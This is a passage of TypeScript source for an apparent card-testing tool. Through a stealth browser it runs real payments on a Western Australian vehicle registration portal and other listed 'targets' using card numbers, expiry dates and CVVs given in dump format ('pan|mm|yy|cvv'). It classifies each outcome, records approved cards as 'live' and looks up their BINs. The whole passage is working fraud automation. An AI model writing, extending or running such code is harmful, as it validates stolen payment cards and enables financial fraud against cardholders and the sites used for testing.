        const lines = fs.readFileSync(hitsFile, 'utf8').split('\n').map(l => l.trim()).filter(Boolean);
        if (lines.length > 0) plate = lines[0];
      }
    }
    if (!plate) {
      // Fallback default known format
      plate = '1AAA111';
    }

    log(`Launching stealth browser for WA DoT Rego with plate ${plate}...`, 'info');
    const launched = await launchStealthBrowser({
      headless: options.headless !== false,
      proxy: false,
    });
    browser = launched.browser;
    context = launched.context;
    page = await context.newPage();

    log(`Navigating to ${target.url}...`, 'info');
    await page.goto(target.url, { waitUntil: 'domcontentloaded', timeout: 35000 });
    await page.waitForTimeout(2000);

    // 1. Enter plate into registration lookup input
    await tryFill(page, [
      '#plateNumber', 'input[name*="plate" i]', 'input[id*="plate" i]',
      'input[type="text"]:visible',
    ], plate, 'Plate Number');

    // 2. Submit Search
    await tryClick(page, [
      'input[type="submit"][value*="Search" i]',
      'button:has-text("Search")', 'input[value*="Search" i]',
    ], 'Search Button');

    await page.waitForTimeout(2500);

    // Check for "No payments currently required"
    const pageText = (await page.innerText('body').catch(() => '')).toLowerCase();
    if (pageText.includes('no payments currently required') || pageText.includes('no payment required')) {
      markPlate(plate, 'no_payment', 'No payments currently required');
      return {
        success: false,
        outcome: 'NO_PAYMENT_DUE',
        target: target.id,
        target_name: target.name,
        card_last4: l4,
        card_number_masked: maskPan(pan),
        details: `Vehicle ${plate} has no payments due. Plate marked in store.`,
        timestamp: new Date().toISOString(),
        duration: ((Date.now() - startTime) / 1000).toFixed(1) + 's',
      };
    }

    // 3. Click Proceed to Confirmation
    const proceeded = await tryClick(page, [
      'input[value*="Proceed to Confirmation" i]',
      'input[value*="Proceed" i]',
      'button:has-text("Proceed")',
    ], 'Proceed Button');

    if (proceeded) {
      await page.waitForTimeout(2000);
      // Terms / Vehicle details confirmation checkbox
      try {
        const cb = page.locator('input[type="checkbox"]').first();
        if (await cb.isVisible({ timeout: 4000 })) {
          await cb.check().catch(async () => {
            await cb.click().catch(() => {});
          });
          log('Vehicle details confirmation checkbox checked', 'info');
        }
      } catch {}

      // Await Wicket AJAX enabling the Continue button before clicking
      const continueBtn = page.locator(
        'input[value*="Continue" i], button:has-text("Continue"), #Continue, input[type="submit"][name*="continue" i]'
      ).first();
      await page.waitForTimeout(1000);
      if (await continueBtn.isVisible({ timeout: 5000 }).catch(() => false)) {
        for (let i = 0; i < 10; i++) {
          const disabled = await continueBtn.isDisabled().catch(() => false);
          if (!disabled) break;
          await page.waitForTimeout(500);
        }
        await continueBtn.click().catch(() => {});
        log('Clicked Continue Button', 'info');
      } else {
        await tryClick(page, [
          'input[value*="Continue" i]', 'button:has-text("Continue")', '#Continue',
        ], 'Continue Button');
      }
      await page.waitForTimeout(2500);

      // Select Term (3 months)
      try {
        const radio = page.locator('input[type="radio"]').first();
        if (await radio.isVisible({ timeout: 4000 })) {
          await radio.check().catch(async () => {
            await radio.click().catch(() => {});
          });
          log('Selected 3 Months registration term radio', 'info');
        } else {
          await page.locator('text=/3 Months/i').first().click().catch(() => {});
        }
      } catch {}
      // Wicket AJAX after radio selection needs settle time
      await page.waitForTimeout(2500);

      // Proceed to Payment
      await tryClick(page, [
        '#proceedToPaymentOrSubmitOrder', 'input[value*="Proceed to Payment" i]',
        'button:has-text("Proceed to Payment")', 'input[value*="Proceed" i]',
      ], 'Proceed to Payment Button', 8000);
      await page.waitForTimeout(4000);
    }

    // 4. Locate payment form and fill all fields (brand, cardholder name, pan, expiry, cvv, terms)
    log('Locating and filling payment gateway form fields...', 'info');
    let { ctx } = await findFormContext(page);

    const fillResult = await fillCardDetails(page, card);

    if (!fillResult.formFound || !fillResult.criticalFieldsFilled) {
      log('fillCardDetails reported incomplete fields, attempting direct context fill...', 'warning');
      const refreshed = await findFormContext(page);
      ctx = refreshed.ctx;

      // Card Brand selection
      const brand = detectBrand(pan);
      const brandLabel = brand === 'visa' ? 'Visa' : 'MasterCard';
      await tryClick(ctx, [
        `input[type="radio"][value*="${brand}" i]`,
        `input[type="radio"][id*="${brand}" i]`,
        `label:has-text("${brandLabel}") input[type="radio"]`,
        `label:has-text("${brandLabel}")`,
        `input[type="radio"][value*="${brandLabel}" i]`,
        `#paymentSection input[type="radio"]:nth-child(${brand === 'visa' ? 1 : 2})`,
      ], `${brandLabel} Radio`, 2000);

      // Cardholder Name
      const holder = card.cardholder_name || (card as any).name || 'Valued Customer';
      await tryFill(ctx, [
        '#cardholdername', '#cardHolderName', '#nameOnCard',
        'input[name*="cardholder" i]', 'input[autocomplete="cc-name"]',
        'input[placeholder*="name" i]',
      ], holder, 'Cardholder Name');

      // Card Number
      const cardFilled = await tryFill(ctx, [
        '#cardnumber', '#CardNumber', 'input[autocomplete="cc-number"]',
        'input[name*="cardNumber" i]',
      ], pan, 'Card Number');

      if (!cardFilled) {
        throw new Error('Payment form card input not found on WA DoT gateway');
      }

      const mm = card.expiry_month.padStart(2, '0');
      let yy = card.expiry_year.trim();
      if (yy.length === 4) yy = yy.slice(2);

      await trySelect(ctx, ['#expirydatemonth', '#ExpiryMonth', 'select[name*="month" i]'], mm, 'Expiry Month') ||
        await tryFill(ctx, ['#expirydatemonth', 'input[placeholder*="MM" i]'], mm, 'Expiry Month');

      await trySelect(ctx, ['#expirydateyear', '#ExpiryYear', 'select[name*="year" i]'], yy, 'Expiry Year') ||
        await tryFill(ctx, ['#expirydateyear', 'input[placeholder*="YY" i]'], yy, 'Expiry Year');

      if (card.cvv) {
        await tryFill(ctx, ['#cvc', '#CVN', 'input[name*="cvn" i]', 'input[placeholder*="CVV" i]'], card.cvv, 'CVV');
      }
    }

    // Sweep dropdowns, terms, and empty inputs on WA DoT payment form
    await selectAnyEmptyDropdowns(ctx);
    await checkAllVisibleTerms(ctx);
    await sweepAndFillEmptyFields(ctx, card, target);

    // Submit Payment
    const submitted = await tryClick(ctx, [
      '#submitbutton', '#btnProcessPayment', 'input[type="submit"][value*="Process" i]',
      'button:has-text("Process payment")', 'button:has-text("Pay")',
    ], 'Process Payment', 5000);

    // Wait for outcome
    let outcome: 'APPROVED' | 'DECLINED' | 'TIMEOUT' | 'ERROR' = 'TIMEOUT';
    let outcomeReason = '';
    const pollStart = Date.now();

    while (Date.now() - pollStart < 20000) {
      await page.waitForTimeout(1500);
      let bodyText = (await page.innerText('body').catch(() => '')).toLowerCase();
      for (const fr of page.frames()) {
        if (fr === page.mainFrame()) continue;
        try {
          bodyText += ' ' + (await fr.locator('body').innerText().catch(() => '')).toLowerCase();
        } catch {}
      }

      const classified = classifyCheckoutOutcome(bodyText, !!submitted, page.url());
      if (classified.status === 'SUCCESS') {
        outcome = 'APPROVED';
        outcomeReason = classified.reason || 'Payment approved';
        break;
      }
      if (classified.status === 'FAILED') {
        outcome = 'DECLINED';
        outcomeReason = classified.reason || 'Payment declined by issuer';
        break;
      }
    }

    screenshotFile = `direct_wadot_${l4}_${Date.now()}.png`;
    await page.screenshot({ path: path.join(directScreenshotsDir, screenshotFile), fullPage: true }).catch(() => {});
    const elapsed = ((Date.now() - startTime) / 1000).toFixed(1) + 's';

    if (outcome === 'APPROVED') {
      recordLiveCard(card, 'wa_dot', outcomeReason);
    }

    const now = new Date().toISOString();
    const binInfo = lookupBin(pan);
    const bin = binInfo?.bin || extractBin(pan);

    return {
      success: outcome === 'APPROVED',
      outcome,
      target: target.id,
      target_name: target.name,
      card_last4: l4,
      card_number_masked: maskPan(pan),
      bin,
      bin_info: binInfo,
      details: outcomeReason || (outcome === 'TIMEOUT' ? 'Timeout awaiting payment confirmation' : 'Declined'),
      timestamp: now,
      transaction_date: now,
      duration: elapsed,
      screenshot: `/screenshots/direct_checkout/${screenshotFile}`,
    };
  } catch (err: any) {
    const elapsed = ((Date.now() - startTime) / 1000).toFixed(1) + 's';
    return {
      success: false,
      outcome: 'ERROR',
      target: target.id,
      target_name: target.name,
      card_last4: l4,
      card_number_masked: maskPan(pan),
      details: err.message || 'WA DoT checkout error',
      timestamp: new Date().toISOString(),
      duration: elapsed,
      error: err.message,
    };
  } finally {
    if (browser) await browser.close().catch(() => {});
  }
}

/** Main dispatcher to test a card against any of the Top 5 targets */
export async function runDirectCheckout(params: {
  targetId: string;
  cardLineOrObject: string | ExtractedCard;
  headless?: boolean;
  plate?: string;
}): Promise<DirectCheckoutResult> {
  let card: ExtractedCard | null = null;
  if (typeof params.cardLineOrObject === 'string') {
    card = extractCardFromLine(params.cardLineOrObject);
  } else if (params.cardLineOrObject && typeof params.cardLineOrObject === 'object') {
    const raw: any = params.cardLineOrObject;
    card = {
      cardholder_name: raw.cardholder_name || raw.cardholderName || raw.card_holder || raw.holder || raw.name || 'Valued Customer',
      card_number: String(raw.card_number || raw.cardNumber || raw.number || raw.pan || '').replace(/\D/g, ''),
      expiry_month: String(raw.expiry_month || raw.expiryMonth || raw.month || raw.mm || '12').padStart(2, '0'),
      expiry_year: String(raw.expiry_year || raw.expiryYear || raw.year || raw.yy || '28').slice(-2),
      cvv: String(raw.cvv || raw.csc || raw.cvc || raw.cvn || ''),
    };
  }

  if (!card || !card.card_number) {
    return {
      success: false,
      outcome: 'ERROR',
      target: params.targetId,
      target_name: TOP_5_TARGETS[params.targetId]?.name || params.targetId,
      card_last4: '',
      card_number_masked: '',
      details: 'Invalid card format or missing card number',
      timestamp: new Date().toISOString(),
      duration: '0.0s',
      error: 'Invalid card input',
    };
  }

  const target = TOP_5_TARGETS[params.targetId];
  if (!target) {
    return {
      success: false,
      outcome: 'ERROR',
      target: params.targetId,
      target_name: params.targetId,
      card_last4: cardLast4(card.card_number),
      card_number_masked: maskPan(card.card_number),
      details: `Unknown target "${params.targetId}". Valid targets: ${Object.keys(TOP_5_TARGETS).join(', ')}`,
      timestamp: new Date().toISOString(),
      duration: '0.0s',
      error: 'Invalid target identifier',
    };
  }

  if (target.id === 'wa_dot') {
    return runWaDotTarget(card, { headless: params.headless, plate: params.plate });
  } else {
    return runBPointDirectTarget(target, card, { headless: params.headless });
  }
}

// CLI Execution Handler
if (process.argv[1] && process.argv[1].endsWith('direct_checkout.ts')) {
  function getArg(flag: string): string {
    const idx = process.argv.indexOf(flag);
    if (idx !== -1 && process.argv[idx + 1]) return process.argv[idx + 1];
    const prefixed = process.argv.find(a => a.startsWith(`${flag}=`));
    if (prefixed) return prefixed.split('=').slice(1).join('=');
    return '';
  }

  const targetArg = getArg('--target') || 'tricare';
  const cardArg = getArg('--card') || '';
  const plateArg = getArg('--plate') || '';
  const headless = !process.argv.includes('--visible') && !process.argv.includes('--headful');
  const outputJson = process.argv.includes('--output-json');

  if (!cardArg) {
    console.error('Usage: npx tsx src/direct_checkout.ts --target <id> --card "<pan>|<mm>|<yy>|<cvv>" [--plate <plate>] [--output-json]');
    process.exit(1);
  }

  runDirectCheckout({
    targetId: targetArg,
    cardLineOrObject: cardArg,
    headless,
    plate: plateArg,
  }).then(result => {
    if (outputJson) {
      console.log(`__RESULT_JSON__:${JSON.stringify(result)}`);
    } else {
      console.log('\n--- Direct Checkout Result ---');
      console.log(JSON.stringify(result, null, 2));
    }
    process.exit(result.success ? 0 : 1);
  }).catch(err => {
    if (outputJson) {
      console.log(`__RESULT_JSON__:${JSON.stringify({ success: false, outcome: 'ERROR', error: err.message })}`);
    } else {
      console.error('Direct checkout failed:', err);
    }
    process.exit(1);
  });
}
